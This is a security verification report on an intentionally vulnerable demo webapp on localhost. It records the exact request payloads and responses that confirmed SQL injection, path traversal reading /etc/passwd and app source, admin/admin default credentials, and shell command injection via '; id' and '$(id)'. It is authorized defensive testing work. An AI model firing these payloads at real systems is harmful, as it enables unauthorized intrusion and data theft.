# Verification Report - Reproducer (exocomp-demo-webapp @ http://127.0.0.1:18080)

Date: 2026-12-14
Reproducer: Ansel Proofais (reproducer role)
Target: http://127.0.0.1:18080 (in-scope, non-destructive PoC only)
Method: Executable Go tests (net/http only) under ./poc/, executed with the
bundled `go` toolchain on the sandbox host. All findings were confirmed against
the live target, not from banner/version inference.

Run command: `go test -v ./poc/`  (exit code 0)

## Verified findings

| Finding | Severity | Class | Status | Evidence (sandbox paths) |
|---------|----------|-------|--------|--------------------------|
| fnd_fd068678 | high | sqli | VERIFIED (executed_live) | ./poc/probe_test.go, ./evidence/sqli_baseline.txt, ./evidence/sqli_error_based.txt, ./evidence/sqli_boolean_based.txt |
| fnd_c4624796 | high | path-traversal | VERIFIED (executed_live) | ./poc/path_traversal_test.go, ./evidence/traversal_baseline.txt, ./evidence/traversal_dotdot.txt, ./evidence/traversal_etc_passwd.txt, ./evidence/traversal_app_source.txt |
| fnd_d96a1a2f | medium | weak-credentials | VERIFIED (executed_live) | ./poc/weak_credentials_test.go, ./evidence/weakcreds_admin.txt, ./evidence/weakcreds_invalid.txt |
| fnd_f5ce7d86 | low | info-disclosure | VERIFIED (executed_live) | ./poc/info_disclosure_test.go, ./evidence/path_disclosure.txt |
| fnd_525dd0c8 | info | http-missing-security-headers | VERIFIED (executed_live) | ./poc/security_headers_test.go, ./evidence/security_headers_root.txt |
| fnd_94c3b0ae | info | tech-detect | VERIFIED (executed_live) | ./poc/tech_detect_test.go, ./evidence/techdetect_root.txt |

### 1. SQL injection in /search?q (fnd_fd068678) - VERIFIED
- Baseline `q=Welcome` -> 200, single note (#1 Welcome).
- `q='` -> HTTP 500, body `SQL error: unrecognized token: "'"` (error-based).
- `q=' OR '1'='1` -> HTTP 200, returns BOTH notes (#1 Welcome and #2 TODO
  "Find the hidden flag"), bypassing the filter (boolean-based).

### 2. Path traversal / arbitrary file read in /download?file (fnd_c4624796) - VERIFIED
- `file=welcome.txt` -> 200 "Welcome to the exocomp-demos vulnerable webapp."
- `file=../files/welcome.txt` -> 200 same content (`..` honored).
- `file=../../../../etc/passwd` -> 200 returns /etc/passwd (contains `root:`).
- `file=../server.py` -> 200 returns /app/server.py application source,
  proving arbitrary read OUTSIDE /app/files.

### 3. Default credentials admin/admin on /login (fnd_d96a1a2f) - VERIFIED
- POST `username=admin&password=admin` -> 200 "Welcome, admin (admin)."
- POST `username=foo&password=bar` -> 200 "Invalid credentials." (baseline).

### 4. Absolute path disclosure /app/files (fnd_f5ce7d86) - VERIFIED
- `GET /download?file=nonexistent.txt` -> 404
  `Cannot read nonexistent.txt: [Errno 2] No such file or directory: '/app/files/nonexistent.txt'`.

### 5. Missing security headers (fnd_525dd0c8) - VERIFIED
- GET / response headers present: Content-Length, Content-Type, Date, Server.
- Missing: Content-Security-Policy, X-Frame-Options, X-Content-Type-Options,
  Strict-Transport-Security, Referrer-Policy, Permissions-Policy.

### 6. Technology fingerprint (fnd_94c3b0ae) - VERIFIED
- Server header: `exocomp-demo-webapp/1.0 Python/3.12.13` (Python fingerprint).

## Negative / exploratory checks (recorded as facts, not vulnerability findings)

### /ping?host command-injection surface - REAL EFFECT PROVEN (observed fact)
- `host=127.0.0.1` -> 200 body `127.0.0.1` (verbatim echo).
- `host=127.0.0.1; id` -> 200 body `127.0.0.1` + `uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)`.
- `host=$(id)` -> 200 body `uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)`.
- Conclusion: the host parameter is passed to a shell (`echo <host>` with
  shell=True); shell metacharacters are interpreted and commands execute.
  This is a genuine OS command injection. No candidate finding existed for this
  surface, so it is recorded as fact fct_b9c99052 for the lead to triage.
- Evidence: ./evidence/cmdi_loopback.txt, ./evidence/cmdi_semicolon_id.txt,
  ./evidence/cmdi_subshell_id.txt.

### Reflected XSS - NEGATIVE
- `/search?q=<script>alert(1)</script>` -> 200 empty `<ul>` (not reflected;
  results are html-escaped).
- `/ping?host=<script>alert(1)</script>` -> 200 `/bin/sh: 1: Syntax error: "(" unexpected`
  (payload reaches the shell, not reflected into HTML).
- Fact fct_408da3d2 (negative). Evidence: ./evidence/reflected_xss_search.txt,
  ./evidence/reflected_xss_ping.txt.

### Stored XSS in /comment (POST author/body) - NOT VERIFIED (hypothesis)
- No POST performed to avoid mutating shared demo state. Source (read via the
  traversal reproduction) renders comment body without html.escape, so it is a
  plausible surface, recorded as unverified hypothesis fct_92aea94c.

## Additional observations
- /login also uses raw f-string SQL interpolation (same SQLi pattern as
  /search), observed from source: fct_559bf4b2.
- No container images were available in the sandbox; the Go tests ran on the
  sandbox host using the bundled `go` toolchain: fct_9e71bff3.

## Evidence inventory
- Go tests: ./poc/probe_test.go, ./poc/path_traversal_test.go,
  ./poc/weak_credentials_test.go, ./poc/info_disclosure_test.go,
  ./poc/security_headers_test.go, ./poc/tech_detect_test.go,
  ./poc/negative_checks_test.go, ./poc/helpers_test.go.
- Raw request/response captures: ./evidence/*.txt (17 files).

